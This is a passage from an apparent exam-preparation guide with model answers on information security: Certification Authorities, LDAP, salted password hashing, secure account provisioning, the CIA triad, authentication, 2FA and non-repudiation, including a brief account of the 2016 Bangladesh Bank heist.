   ![Digital signature creation and verification using a private and public key pair](images/digital-signature-gfg.webp)

   *Hash the document → encrypt the hash with your **private key** → attach it. The receiver decrypts it with your **public key** and compares it with a hash they compute themselves; if the two match, the document is genuine and unaltered. (Diagram: GeeksforGeeks, "Digital Signatures".)*

### 7. (b) Write down the purpose of Certification Authority (CA) in Digital Signature. *[BPSC Sub-Assistant Engineer (Ministry of Agriculture) 2021 CMPCT 797 (ET: N/A)]*

Answer: A Certification Authority (CA) is a trusted third party that issues, manages and revokes digital certificates, binding a public key to a verified identity.

    Purposes of the CA

    1. Identity verification
    - Before issuing a certificate, the CA verifies that the applicant genuinely is the person or organisation they claim to be. This is the foundation of the whole trust model.

    2. Binding a public key to an identity
    - The core problem in public key cryptography is knowing that a public key really belongs to the claimed owner. Without a CA, an attacker could publish their own key labelled "Bangladesh Bank". The certificate, signed by the CA, is the proof of that binding.

    3. Issuing digital certificates
    - The CA issues an X.509 certificate containing the owner's name, public key, validity period, serial number and the CA's own digital signature.

    4. Signing certificates with its own private key
    - The CA's signature is what makes the certificate trustworthy. Verifiers already trust the CA's root certificate, which is pre-installed in browsers and operating systems.

    5. Maintaining a Certificate Revocation List (CRL) / OCSP
    - If a private key is compromised or an employee leaves, the certificate must be invalidated before its expiry date. The CA publishes revocation information so verifiers can check current status.

    6. Establishing the chain of trust
    - Root CA → Intermediate CA → End-entity certificate. A verifier follows this chain up to a root it already trusts.

    7. Key lifecycle management
    - Renewal, re-issuance and archival of certificates.

    In Bangladesh
    - Licensed Certifying Authorities operate under the Controller of Certifying Authorities (CCA), established under the ICT Act 2006. Their certificates give digital signatures legal standing.

    - Without a CA, digital signatures would still prove that the SAME key signed two documents, but not WHOSE key it is — which is precisely what makes a man-in-the-middle attack on unauthenticated key exchange possible.

   Why a CA is needed
   ![A digital signature verified using the sender's public key, which a certificate authority vouches for](images/digital-signature-gfg.webp)

   *Without a CA, nothing stops an attacker publishing a public key under someone else's name. The **Certification Authority** verifies the identity before issuing the certificate, signs that certificate with its own key, publishes revocation information (CRL/OCSP), and acts as the trusted third party both sides already rely on. The whole chain of trust in PKI ends at a root CA your system already trusts. (Diagram: GeeksforGeeks, "Digital Signatures".)*

## Other (LDAP, Password Protection) (3)

### 1. Write down the full form of LDAP? *[BARI Assistant Maintenance Engineer 15.11.2025 CMPCT 1451 (ET: N/A)]*

Answer: **LDAP — Lightweight Directory Access Protocol.**

   What it is
   - An **application-layer protocol** for reading and maintaining a **distributed directory service** over a TCP/IP network — in practice, the organisation's central list of users, groups, computers and their attributes.
   - "Lightweight" distinguishes it from the older, very heavy **X.500 DAP** standard that it simplified.
   - Default ports: **389** for LDAP, **636** for **LDAPS** (LDAP over SSL/TLS). Plain 389 can also be upgraded to encrypted with **StartTLS**.

   How the data is organised
   - Entries are stored in a **hierarchical tree** called the **Directory Information Tree (DIT)**, read from the leaf upward.

| Abbreviation | Meaning | Example |
|---|---|---|
| `dc` | domain component | `dc=bank,dc=com` |
| `ou` | organisational unit | `ou=IT` |
| `cn` | common name | `cn=Rahim` |
| `uid` | user id | `uid=rahim` |
| `dn` | distinguished name — the full unique path | `cn=Rahim,ou=IT,dc=bank,dc=com` |

   ```
                    dc=com
                       |
                    dc=bank
              /        |        \
          ou=IT    ou=Finance   ou=HR
            |
        cn=Rahim   <- one entry, with attributes:
                      mail, telephoneNumber, memberOf, userPassword
   ```

   Main operations
   - `bind` (authenticate), `search`, `compare`, `add`, `modify`, `delete`, `unbind`.

   What it is used for
   - **Centralised authentication** — one username and password works for email, file shares, the VPN, the intranet and business applications. This is the basis of **single sign-on**.
   - **User and group management** — one place to create a joiner, change a role, or disable a leaver across every system at once.
   - **Authorisation** — group membership (`memberOf`) decides who may access what.
   - **Address book** — email clients look up colleagues' addresses and phone numbers.

   Implementations
   - **Microsoft Active Directory** — by far the most widely deployed; it speaks LDAP and adds Kerberos and group policy.
   - **OpenLDAP** (open source), **Apache Directory Server**, **389 Directory Server**, **Novell eDirectory**.

   Points to note
   - A directory is **read-optimised**: LDAP is designed for very many reads and few writes, which is why it is not a general-purpose database.
   - Always use **LDAPS or StartTLS**. A plain `bind` on port 389 sends the password in clear text across the network.

### 2. ১৮. পাসওয়ার্ড সুরক্ষা জন্য যে পদ্ধতি ব্যবহার করা হয় তার নাম কী? *[BPSC Ministry of Women and Children Affairs Assistant Programmer (CSE) 2021 CMPCT 942 (ET: N/A)]*

Answer: The method used to protect passwords is hashing with a salt — commonly called salted hashing.

    How it works
    - The password is never stored. Instead, a random value called a salt is generated for each user and appended to the password, and the combination is passed through a one-way hash function.
    - Only the salt and the resulting hash are stored.
    - At login, the entered password is combined with the stored salt, hashed the same way, and the two hashes are compared.

    ```
    Stored = salt + Hash(password + salt)
    ```

    Why hashing rather than encryption
    - Hashing is one-way. Even if the entire database is stolen, the original passwords cannot be recovered. Encryption is reversible, so a stolen key would expose every password.

    Why the salt is essential
    - Without a salt, two users with the same password produce the same hash, and pre-computed rainbow tables can reverse common passwords instantly.
    - A unique random salt per user makes every hash different and renders rainbow tables useless.

    Recommended algorithms
    - bcrypt, Argon2 and PBKDF2 — deliberately SLOW, which limits an attacker to a few thousand guesses per second instead of billions.
    - MD5 and SHA-1 must not be used for passwords: they are fast by design, which is exactly the wrong property here.

    Supporting measures
    - Strong password policy, account lockout after failed attempts, multi-factor authentication, and never transmitting passwords except over TLS.

### 3. A new employee joins the bank. Describe the process of creating a new user account for them, focusing on security best practices (e.g., password policies). *[Combined Bank Officer (IT) 03.01.2026 debug it (ET: N/A)]*

Answer: The account is created only after an approved request from HR. The IT admin then makes a unique user ID, gives only the access the job needs (least privilege), sets a temporary password that must be changed at first login, turns on multi-factor authentication (MFA), and records everything.

Process
```
HR confirms joining
      |
      v
Written request + approval by the branch or department manager
      |
      v
Create a unique user ID (for example in Active Directory)
      |
      v
Add the user to a role group (for example "Teller")  -> least privilege
      |
      v
Set a random temporary password + "must change at next logon"
      |
      v
Enrol MFA, give the password safely, train the user
      |
      v
Test the login, record it in the log, review access regularly
```

Main steps
- Verify: check the employee ID, post and branch with HR. Never create an account from a phone call only.
- Unique ID: one person, one account. No shared or generic accounts, so every action can be traced to a person.
- Role-based access: give rights through a role group. A teller gets the teller screen, not loan approval or admin rights. Do not copy the rights of an old colleague.
- Safe handover: give the user ID and the temporary password by two different ways, never together in one email.
- Training: the user signs the IT security policy and learns about phishing.

Password policy

| Rule | Good practice |
|---|---|
| Length | At least 15 characters if the password is used alone, at least 8 with MFA (NIST SP 800-63B, Revision 4) |
| Blocked passwords | Reject common, leaked and easy ones such as `Bank@123` or the user's name |
| Change | At first login, and at once if it may be leaked |
| Reuse | Do not use the same password on other systems |
| Lockout | Lock or slow down after a few wrong tries |
| Storage | Save only a salted hash, never plain text |
| Sharing | Never share it or write it on paper |

Other security settings
- MFA for all users, especially for core banking, VPN and email.
- Automatic screen lock after a few idle minutes.
- Login only in office hours or from bank computers, where possible.
- Save login logs and watch for unusual activity.

Points to note
- Maker-checker: one officer creates the account and another approves it.
- Update the rights when the person changes post, and disable the account on the last working day.
- Many banks still ask for mixed characters and a change every 60 to 90 days. New NIST guidance does not ask for this. It prefers long passwords, a blocklist and MFA. Follow the bank's own policy.

# Security Principles (CIA Triad) (15)

## 1. Person A gives Person B access to an account. Person B discovers a weakness and subsequently sends an unauthorized or malicious request that appears to originate from Person A. Answer the following: *[BPDB Assistant Engineer (CSE) 09.10.2026 (ET: N/A)]*
(i) Which property of the CIA triad is violated when an unauthorized person modifies data? (ii) What is the attack called when someone pretends to be another user? (iii) What security mechanism should be used to verify the identity of the person making a request? (iv) What security problem arises when multiple people share the same user account? (v) What measures should an organization implement to prevent this problem and maintain accountability?

   Answer (i): Integrity. Integrity means data may be changed only by an authorized person in an authorized way, so an unauthorized modification breaks it. (Confidentiality = no unauthorized reading, Availability = the service stays usable.)

   Answer (ii): Impersonation, also called a spoofing or masquerade attack. Here the request only looks as if it came from Person A, so it is identity spoofing; when a victim session is abused to send such a request it is called request forgery (CSRF).

   Answer (iii): Authentication - proving that the requester really is who they claim to be.
   - Multi-factor authentication: password (something you know) + OTP or hardware token (something you have) + biometric (something you are).
   - Digital signature or certificate on the request, which also gives non-repudiation.
   - After authentication, authorization (access control) decides what that identity is allowed to do.

   Answer (iv): A shared account destroys accountability. Every action appears under one user ID, so the audit log cannot say who actually did it, non-repudiation is lost, forensic investigation after an incident fails, and access cannot be revoked for one person without disturbing all the others.

   Answer (v): Measures that restore accountability
   - Give every person a unique user ID and forbid credential sharing in the security policy.
   - Enforce multi-factor authentication and a strong password policy with periodic change.
   - Apply role-based access control with least privilege, so an ID holds only the rights its job needs.
   - Keep tamper-proof audit logs (who, what, when, from where) and review them regularly.
   - Use privileged access management for admin accounts: check-out, time limit and session recording.
   - Revoke access on transfer or exit, and run periodic access reviews.

## 2. (a) What is the CIA triad of information system? Briefly describe its each component. *[NPCBL Sub-Assistant Engineer (Cyber Security Analyst) 11.07.2026 (ET: N/A)]*

Answer: The CIA triad is the foundational model of information security, defining the three properties every security control ultimately serves.

   ![The CIA triad drawn as a triangle with confidentiality, integrity and availability at its three corners, each supporting the others as the foundation of information security](images/cia-triad-gfg.webp)

   *All three are needed together. Data that is perfectly secret but unavailable is useless, and data that is available but has been altered is worse than useless. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

   (a) Confidentiality
   - Prevents unauthorised disclosure of information.
   - Achieved by: encryption at rest and in transit, strong authentication, role-based access control, least privilege, data classification and labelling, physical security.
   - Threats: data breach, eavesdropping, phishing, insider disclosure, stolen device.
   - Banking example: a customer's account balance must be visible only to that customer and authorised staff.

   (b) Integrity
   - Ensures data is accurate, complete and modified only by authorised parties in authorised ways.
   - Achieved by: cryptographic hashing, digital signatures, message authentication codes, checksums, database constraints, audit trails, version control, maker-checker approval.
   - Threats: unauthorised modification, man-in-the-middle tampering, malware corruption, human error.
   - Banking example: a transfer of 5,000 taka must not become 50,000 taka in transit or in storage.

   (c) Availability
   - Ensures authorised users can access systems and data whenever required.
   - Achieved by: redundancy and clustering, load balancing, backups with tested restores, DR site, UPS and generators, DDoS protection, capacity planning, patching.
   - Threats: DDoS, ransomware, hardware failure, power outage, natural disaster.
   - Banking example: ATMs and internet banking must work at 2 a.m. on a holiday.

   - Two further principles are often added to the triad: Authenticity (the data really is from who it claims) and Non-repudiation (the sender cannot deny sending it). Together these five are sometimes called the Parkerian or extended model.

## 3. What does CIA stand for in information security? Explain each component briefly. *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)]*

Answer: CIA stands for Confidentiality, Integrity and Availability — the three fundamental goals of information security, known as the CIA triad.

   Confidentiality
   - Ensures that information is accessible only to those authorised to see it.
   - Protects against unauthorised disclosure.
   - Controls: encryption, access control, authentication, least privilege, data classification.
   - Violated by: data breach, eavesdropping, shoulder surfing, stolen credentials.

   Integrity
   - Ensures that information is accurate, complete and has not been altered by anyone unauthorised.
   - Protects against unauthorised modification.
   - Controls: hashing, digital signatures, checksums, version control, access control, audit logs.
   - Violated by: unauthorised modification of records, man-in-the-middle alteration, malware corruption.

   Availability
   - Ensures that information and systems are accessible to authorised users whenever needed.
   - Protects against disruption of access.
   - Controls: redundancy, backups, failover clusters, DDoS protection, UPS and generators, disaster recovery.
   - Violated by: DDoS attack, ransomware, hardware failure, natural disaster.

   How they interact
   - The three often pull against each other. Heavy encryption and strict access control strengthen confidentiality but can reduce availability. A completely open system is highly available but has no confidentiality.
   - Security design is therefore about BALANCE, chosen according to the data's sensitivity. A hospital emergency system prioritises availability; a classified document prioritises confidentiality.

   The three goals
   ![The CIA triad of information security: confidentiality, integrity and availability, drawn as the three sides of one triangle](images/cia-triad-gfg.webp)

   ***Confidentiality** — only authorised people can read the data; enforced by encryption, access control and authentication. **Integrity** — the data cannot be changed without detection; enforced by hashing, digital signatures, checksums and version control. **Availability** — the data and service are there when needed; enforced by redundancy, backups, DDoS protection and disaster recovery. Security means all three at once: a perfectly confidential system nobody can reach has still failed. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

## 4. What is authentication and authorization? What is the CIA triad in cyber security? How does it work? *[Combined Bank Officer (IT) 03.01.2026 debug it (ET: N/A)]*

Answer:

   (a) Authentication vs Authorisation

   | Point | Authentication | Authorisation |
   |---|---|---|
   | Question answered | Who are you? | What are you allowed to do? |
   | Purpose | Verify identity | Grant or deny permissions |
   | Order | Comes first | Comes after authentication |
   | Method | Password, OTP, biometrics, certificate | Access control lists, roles, permissions |
   | Visible to user | Yes — the user actively proves identity | Usually invisible, enforced silently |
   | Example | Logging into internet banking | Being allowed to view your own account but not another customer's |

   - Related terms: identification (claiming an identity) precedes authentication; accounting/auditing (recording what was done) follows authorisation. Together they form AAA.

   (b) The CIA triad
   - Confidentiality — only authorised people can access the information.
   - Integrity — the information is accurate and unaltered.
   - Availability — the information is accessible when needed.

   (c) How it works in practice — an online banking example
   - Confidentiality is enforced by TLS encrypting the session, by the password and OTP restricting access, and by the account being visible only to its owner.
   - Integrity is enforced by the transaction being hashed and signed, so the amount cannot be altered in transit, and by audit logs recording every change.
   - Availability is enforced by redundant servers, a DR site, DDoS protection and 24/7 monitoring, so the service is reachable when the customer needs it.

   - Each control usually serves one leg of the triad primarily, and a complete security design must address all three deliberately rather than assuming one covers the others.

   Where the triad fits
   ![Confidentiality, integrity and availability shown as the three components of the CIA triad](images/cia-triad-gfg.webp)

   ***Authentication** answers "who are you?" — password, OTP, biometric, certificate. **Authorisation** answers "what are you allowed to do?" — roles and permissions, checked after authentication. The two together deliver **confidentiality** and support **integrity**; the third leg, availability, comes from redundancy and resilience. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

## 5. Describe how the principles of Confidentiality, Integrity, and Availability work together to protect organizational data, and provide one real-world example of a security breach where one or more of these principles were compromised. *[Combined Bank Senior Officer (IT) 17.10.2025 CMPCT 1428 (ET: E-Zone)]*

Answer:

   (a) How the three work together
   - All three are required simultaneously. Protecting only one leaves the data effectively unprotected.
   - Confidentiality without availability is useless — data encrypted so thoroughly that nobody can retrieve it serves no business purpose.
   - Availability without confidentiality is dangerous — a database open to everyone is always available and completely insecure.
   - Integrity underpins both — data that is available and secret but WRONG causes decisions to fail. A bank whose balances are accurate is more important than one whose balances are merely secret.

   The balance is set by context
   - A hospital emergency system weights availability highest — a doctor must reach the record instantly.
   - A classified intelligence document weights confidentiality highest — better inaccessible than disclosed.
   - A banking ledger weights integrity highest — a wrong balance is worse than a slow one.

   Layered controls serve all three at once
   - Encryption serves confidentiality; hashing and signatures serve integrity; redundancy and backups serve availability. Access control and monitoring serve all three.

   (b) Real-world example — the Bangladesh Bank heist, February 2016
   - Attackers compromised the bank's SWIFT terminal and issued 35 fraudulent transfer instructions totalling about USD 951 million, of which USD 81 million reached accounts in the Philippines.

   Which principles were compromised
   - Confidentiality — attackers obtained SWIFT operator credentials and had read access to the payment system and internal network for weeks beforehand.
   - Integrity — fraudulent payment instructions were INJECTED into the system and appeared legitimate. Malware also altered the SWIFT software's database checks so the fraudulent messages passed validation.
   - Availability — malware manipulated the printer that produced confirmation slips, so staff did not see the transactions. The attack was also timed across a weekend and holidays to delay detection.

   Contributing weaknesses
   - Flat network with no segmentation between the SWIFT terminal and the general network, weak second-hand network equipment, no multi-factor authentication on critical systems, and insufficient monitoring.

   - The lesson: the attack succeeded not by breaking cryptography but by breaching all three principles through ordinary control failures — segmentation, authentication, monitoring and logging.

   The three working together
   ![The CIA triad with confidentiality, integrity and availability as the three sides of information security](images/cia-triad-gfg.webp)

   *Take a bank's transaction record. **Confidentiality** keeps the balance visible only to the account holder and authorised staff. **Integrity** guarantees the amount is exactly what was authorised and that no one has altered it. **Availability** means the customer can reach the account at 2 a.m. on a holiday. Lose any one and the other two lose their value. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

## 6. Preserving confidentiality integrity and availability of data is a restatement of the concern over falsification, interception, masquerade and denial of service. Explain how the first three concepts relate to the last four. *[Bangladesh Bank Assistant Programmer 03.02.2023 CMPCT 435 (ET: BIBM)]*

Answer: Each of the four threats attacks one or more of the three principles. The mapping is as follows.

   | Threat | Principle violated | Explanation |
   |---|---|---|
   | Interception | Confidentiality | An unauthorised party gains access to data in transit or at rest. Nothing is changed and nothing stops working — only secrecy is lost. This is a passive attack |
   | Falsification | Integrity | Data is created, altered or deleted without authorisation, so it is no longer accurate. An active attack |
   | Masquerade | Confidentiality AND Integrity | An attacker impersonates a legitimate entity. Posing as a valid user gives them access to data they should not see (confidentiality) and lets them issue instructions as that user (integrity). It also violates authenticity |
   | Denial of Service | Availability | Legitimate users are prevented from accessing the system. No data is read or altered — only access is destroyed |

   Detailed relationships

   Confidentiality ← Interception and Masquerade
   - Interception breaks confidentiality directly, by reading data in transit. Countermeasure: encryption.
   - Masquerade breaks it indirectly, by obtaining authorised access under a false identity. Countermeasure: strong authentication and MFA.

   Integrity ← Falsification and Masquerade
   - Falsification is the direct attack — modifying a payment amount or a database record. Countermeasure: hashing, digital signatures, audit trails.
   - Masquerade enables it, because an attacker acting as an authorised user can make changes that appear legitimate. Countermeasure: authentication plus segregation of duties and maker-checker approval.

   Availability ← Denial of Service
   - The only one of the four that attacks availability. Countermeasure: redundancy, DDoS protection, capacity planning, backups.

   Grouping by attack nature
   - Passive — interception only. Hard to detect, easy to prevent with encryption.
   - Active — falsification, masquerade and DoS. Harder to prevent, easier to detect with integrity checks and monitoring.

   - The statement in the question is therefore accurate: the three positive goals (C, I, A) and the four negative threats describe the same security problem from opposite directions — what we want to preserve, and what would destroy it.

   What the statement restates
   ![Confidentiality, integrity and availability as the three sides of the CIA triad](images/cia-triad-gfg.webp)

   *"Preserving confidentiality, integrity and availability of data" is the textbook definition of **computer security** (information security) itself — it is the CIA triad stated in words. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

## 7. What is CIA Triad? *[EGCB Sub-Divisional Engineer (ICT) 28.01.2023 CMPCT 563 (ET: BUET)], [Teletalk Assistant Manager (IT) 2023 CMPCT 465 (ET: N/A)]*

Answer: The CIA triad is the core model of information security, consisting of three principles that every security control exists to protect.

   | Principle | Meaning | Achieved by | Violated by |
   |---|---|---|---|
   | Confidentiality | Only authorised people can access the data | Encryption, access control, authentication, least privilege | Data breach, eavesdropping, phishing |
   | Integrity | Data is accurate and unaltered | Hashing, digital signatures, checksums, audit logs | Unauthorised modification, MITM tampering |
   | Availability | Data and systems are accessible when needed | Redundancy, backups, DR site, DDoS protection | DDoS, ransomware, hardware failure |

   Why the triad matters
   - It gives a complete framework for assessing security. Every threat can be classified by which leg it attacks, and every control by which leg it protects.
   - It forces balance. Strengthening one leg often weakens another, so the design must be deliberate rather than accidental.

   Extended model
   - Two further properties are commonly added: Authenticity (the data genuinely originates from the claimed source) and Non-repudiation (the originator cannot later deny it).

   Mapping attacks to the triad

   | Attack | Principle violated |
   |---|---|
   | Eavesdropping, data theft | Confidentiality |
   | Data tampering, MITM modification | Integrity |
   | DDoS, ransomware | Availability |

   The triad
   ![The three principles of the CIA triad — confidentiality, integrity and availability](images/cia-triad-gfg.webp)

   *The CIA triad is the three-part definition of information security: keep data **secret** from those who should not see it, keep it **accurate and unaltered**, and keep it **accessible** to those who should have it. Every control you can name serves one of the three. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

## 8. Information System কী? Information Syetem -এর সুরক্ষায় প্রয়োজনীয় পদক্ষেপ সংক্ষেপে বর্ণনা করুন? *[41th BCS 2021 CMPCT 883-884 (ET: N/A)]*

Answer:

   (a) Information System
   - An organised combination of people, hardware, software, data, networks and procedures that collects, processes, stores and distributes information to support decision making and operations in an organisation.

   Five components
   - Hardware — servers, computers, network devices, storage.
   - Software — operating systems, databases, applications.
   - Data — the raw facts and the information produced from them.
   - People — users, operators, analysts, administrators.
   - Procedures — the documented rules for operating the system.

   Types
   - TPS (transaction processing), MIS (management reporting), DSS (decision support), ESS (executive support), ERP, CRM.

   (b) Necessary steps to secure an information system

   Technical measures
   - Access control — strong authentication, multi-factor authentication, role-based permissions, least privilege.
   - Encryption of data at rest and in transit.
   - Firewall, IPS and network segmentation to contain any breach.
   - Antivirus and EDR on every endpoint.
   - Patch management — the single most effective technical control.
   - Backup following the 3-2-1 rule, with tested restores.
   - Logging and monitoring through a SIEM.

   Physical measures
   - Controlled access to server rooms with biometrics and CCTV, UPS and generator, fire detection and clean-agent suppression, environmental monitoring.

   Administrative measures
   - Written security policy and acceptable use policy.
   - Security awareness training for all staff, with simulated phishing.
   - Incident response plan and business continuity / DR plan, both tested.
   - Segregation of duties and maker-checker approval for financial operations.
   - Regular audit and VAPT.
   - Vendor risk assessment and background verification at recruitment.

   Legal and compliance
   - Compliance with the Bangladesh Bank ICT Security Guideline, ISO 27001 and applicable data protection law.

   - Guiding principle: defence in depth — technical, physical and administrative layers together, since no single control is sufficient.

## 9. What is non-repudiation in network security? Give a proper example. *[Bangladesh Water Development Board Assistant Programmer 2018 CMPCT 1189 (ET: N/A)]*

Answer: Non-repudiation is the assurance that someone cannot later DENY having sent a message or performed an action. It provides undeniable proof of origin and of delivery.

   Why it is needed
   - Authentication proves who someone is at the time of the transaction. Non-repudiation proves it AFTERWARDS, to a third party such as a court or auditor, even if the person now denies it.

   How it is achieved
   - Digital signatures — the primary mechanism. The sender signs with their PRIVATE key, which only they possess. Anyone can verify it with the public key, so the sender cannot credibly claim someone else produced it.
   - Digital certificates from a trusted CA, binding that key to a verified identity.
   - Audit logs and timestamps, ideally from a trusted timestamping authority.
   - Blockchain, where records are immutable and publicly verifiable.

   Proper example — a bank payment instruction
   - A corporate customer sends an instruction to transfer 50 lakh taka, signed with their private key.
   - The bank verifies the signature with the customer's public key from their certificate and executes the transfer.
   - Later the customer claims they never authorised it and demands a refund.
   - The bank produces the signed instruction. Since only the customer holds that private key, the signature could not have been produced by anyone else. The customer cannot repudiate the transaction.
   - Without a digital signature, the bank would have only its own logs, which the customer could argue were fabricated.

   Second example — email
   - A digitally signed email proves the sender wrote it. An ordinary unsigned email proves nothing, because the From address is trivially forged.

   Where non-repudiation sits
   - It is not part of the original CIA triad; it is added in the extended model alongside authenticity. It is the property that makes electronic contracts, e-tendering and digital banking legally workable, and it is why the ICT Act 2006 gives digital signatures legal recognition in Bangladesh.

## 10. Explain Confidentiality and integrity. Can you have integrity without confidentiality? Justify your answer. *[Combined 3 Bank AE (IT)/ AHME/ SO 24.12.2021 (ET: ANZA)]*

Answer: Confidentiality means only authorised people can read the information. Integrity means the information is not changed or destroyed in an unauthorised way, and any change can be detected. Yes, we can have integrity without confidentiality: data can be open for everyone to read and still be protected against tampering.

![The CIA triad drawn as a triangle with confidentiality, integrity and availability as its three parts](images/cia-triad-gfg.webp)

*Confidentiality and integrity are two of the three goals of the CIA triad; availability is the third.*

Confidentiality
- It keeps information secret from people who are not allowed to see it.
- How we get it: `encryption`, `access control`, strong authentication, least privilege.
- Breach example: an attacker sniffs unencrypted network traffic and reads a customer's account balance.

Integrity
- It keeps information accurate, complete and genuine. Only authorised people can change it, in authorised ways.
- How we get it: `hash functions`, `MAC` (message authentication code), `digital signatures`, checksums, audit logs.
- Breach example: a transfer of 5,000 taka is changed to 50,000 taka on its way to the bank server.

| Point | Confidentiality | Integrity |
|---|---|---|
| Protects against | Unauthorised reading or disclosure | Unauthorised changing or deleting |
| Question it answers | Who can see the data? | Is the data still correct and genuine? |
| Main tools | Encryption, access control | Hashing, MAC, digital signature |
| Attack that breaks it | Eavesdropping, data leak | Tampering, man-in-the-middle modification |

Can you have integrity without confidentiality?

Yes. The two goals are independent. Integrity only asks "has the data been changed?". It does not care who reads the data.

Example
- A software company publishes an update file in plain form and signs it with its private key. Anyone can download and read the file, so there is no confidentiality.
- Before installing, the user's computer checks the signature with the company's public key. If even one byte was changed, the check fails and the change is caught. That is integrity.
- Other examples: a digitally signed but unencrypted email; an exam result or gazette published on a public website with a digital signature; a public blockchain, where anyone can read every transaction but nobody can change an old block without being noticed.

Points to note
- A plain hash printed on the same web page is weak protection: an attacker who replaces the file can replace the hash too. A digital signature or MAC uses a key, so the attacker cannot forge it.
- The opposite is also true: encryption alone gives confidentiality but not integrity. An attacker may flip encrypted bits without knowing the key. That is why modern protocols use authenticated encryption (for example AES-GCM), which gives both.
- A digital signature gives integrity, authentication and non-repudiation, but never confidentiality.

## 11. What is Two-Factor Authentication (2FA)? Define the CIA Triad. *[Bangladesh Bank Data Entry Operator 16.10.2026]*

Answer: Two-Factor Authentication (2FA) is a login method that asks for two different kinds of proof of identity before giving access, for example a password plus a one-time code on your phone. The CIA Triad is the basic model of information security: Confidentiality, Integrity and Availability.

Two-Factor Authentication (2FA)
- Authentication means proving that you are really the user you claim to be.
- A password alone is one factor. If it is stolen, the attacker gets in.
- 2FA adds a second factor from a different category. Two passwords are not 2FA, because both are "something you know".

| Factor type | Meaning | Examples |
|---|---|---|
| Knowledge | Something you know | Password, PIN, security question |
| Possession | Something you have | Mobile phone (SMS OTP, authenticator app), smart card, hardware token |
| Inherence | Something you are | Fingerprint, face, iris |

Example
- At an ATM you insert the card (something you have) and type the PIN (something you know).
- In internet banking you type the password, then the OTP sent to your phone.

Why it helps: even if a hacker steals the password, they still need your phone or fingerprint, so the account stays safe.

CIA Triad

![The CIA triad: confidentiality, integrity and availability shown as the three sides of a triangle](images/cia-triad-gfg.webp)

*The three goals every security control tries to protect.*

| Part | Meaning | How it is protected | Bank example |
|---|---|---|---|
| Confidentiality | Only authorised people can read the data | Encryption, access control, 2FA | Only the account holder sees the balance |
| Integrity | Data is correct and not changed without permission | Hashing, digital signatures, checksums, audit logs | A transfer amount cannot be altered on the way |
| Availability | Data and services are ready when needed | Backups, redundant servers, UPS, DDoS protection | ATM and online banking work 24/7 |

Points to note
- 2FA mainly protects confidentiality, because it stops unauthorised logins.
- An attack usually breaks one part of the triad: data theft breaks confidentiality, tampering breaks integrity, and a DDoS attack breaks availability.

## 12. Explain the basic concepts of internet security. *[BPSC Technical (Computer technology) 2025 (ET: BPSC)]*

Answer: Internet security is the set of rules, tools and practices that protect computers, networks and data from attacks that come through the internet. Its basic concepts are the CIA triad (confidentiality, integrity, availability), authentication and access control, encryption, firewalls, malware protection, secure protocols such as HTTPS, and safe user behaviour.

![The CIA triad: confidentiality, integrity and availability as the three goals of information security](images/cia-triad-gfg.webp)

*The three goals every internet security measure tries to protect.*

The CIA triad (the goals)
- `Confidentiality`: only authorised people can read the data. Example: your bank balance is seen only by you.
- `Integrity`: data is not changed without permission. Example: a Tk 500 transfer cannot be changed to Tk 50,000 on the way.
- `Availability`: the system and data are ready when users need them. Example: the bank website stays up during a DDoS attack.

Main concepts (the tools)
- Authentication: checking who you are, by password, PIN, OTP, fingerprint. `Multi-factor authentication (MFA)` uses two or more of these.
- Authorization and access control: deciding what an authenticated user may do (read, write, delete).
- Encryption: turning readable data (plaintext) into unreadable data (ciphertext) with a key. Symmetric uses one key (AES); asymmetric uses a public and private key pair (RSA).
- Secure protocols: `HTTPS` (HTTP over SSL/TLS) encrypts web traffic. `VPN` makes an encrypted tunnel over the public internet.
- Firewall: hardware or software that checks incoming and outgoing traffic and blocks what breaks the rules.
- Antivirus / anti-malware: finds and removes viruses, worms, trojans, ransomware and spyware.
- Digital certificates and signatures: prove that a website or a message really comes from who it claims.
- Patching and updates: fix known security holes in the OS and software.
- Backup: keeps a copy of data so it can be restored after an attack.

Common internet threats
- Malware, phishing (fake emails and sites), man-in-the-middle attacks, DoS/DDoS, password attacks, and SQL injection on websites.

```
 User ---[strong password + OTP]---> Login (authentication)
   |
   | HTTPS / TLS (encrypted channel)
   v
 Firewall ---> Web server (patched) ---> Database (encrypted, backed up)
```

Points to note
- Security works in layers (`defense in depth`): if one layer fails, the next one still protects.
- The user is often the weakest link. Never share passwords or OTPs, and check for `https://` and the lock icon.
- Internet security is a part of the wider field of cyber security.

## 13. 6. (b) কম্পিউটার সিকিউরিটিতে Authentication ও Authorization বলতে কি বুঝায়? *[EGCB Sub-Assistant Engineer (ICT) 2022 (ET: BUET)]*

Answer: (Answered in English, as required for IT topics.) Authentication means checking who the user is (proving identity). Authorization means deciding what that verified user is allowed to do (which files, pages or actions they may use). Authentication always comes first, then authorization.

Authentication
- It answers the question "Who are you?".
- The system checks a credential against what it has stored.
- Three kinds of factors are used:
- Something you know: password, PIN.
- Something you have: OTP on mobile, smart card, security token.
- Something you are: fingerprint, face, iris (biometrics).
- Using two or more of these together is called multi-factor authentication (MFA).
- Example: you type your username and password and an OTP to log in to internet banking.

Authorization
- It answers the question "What are you allowed to do?".
- After login, the system checks the user's permissions, role or access list.
- It is usually done with access control models such as RBAC (role-based access control) or ACL (access control list).
- Example: after login, a bank teller can view customer accounts but cannot approve a large loan; a manager can approve it.

Simple example (office building)
- Showing your ID card at the gate is authentication.
- Your card opening only your own floor and not the server room is authorization.

| Point | Authentication | Authorization |
|---|---|---|
| Question | Who are you? | What can you do? |
| Purpose | Verify identity | Give permission |
| Order | First | After authentication |
| Based on | Password, OTP, biometrics | Roles, policies, access rights |
| Seen by user? | Yes, user gives credentials | Mostly no, decided by the system |
| Example technology | Login, MFA, OpenID Connect | RBAC, ACL, OAuth 2.0 scopes |
| Failure message | "Invalid username or password" (401) | "Access denied" (403) |

Points to note
- A user can be authenticated but still not authorized for a resource.
- Both are part of AAA: Authentication, Authorization and Accounting (logging what the user did).
- Do not mix them up: OAuth 2.0 is for authorization; OpenID Connect adds authentication on top of it.

## 14. Explain three fundamental principles of information security. *[Bangladesh Bank Data Entry Operator 16.10.2026]*

Answer: The three fundamental principles of information security are Confidentiality, Integrity and Availability. Together they are called the CIA triad. They keep information secret from outsiders, correct, and ready for use when it is needed.

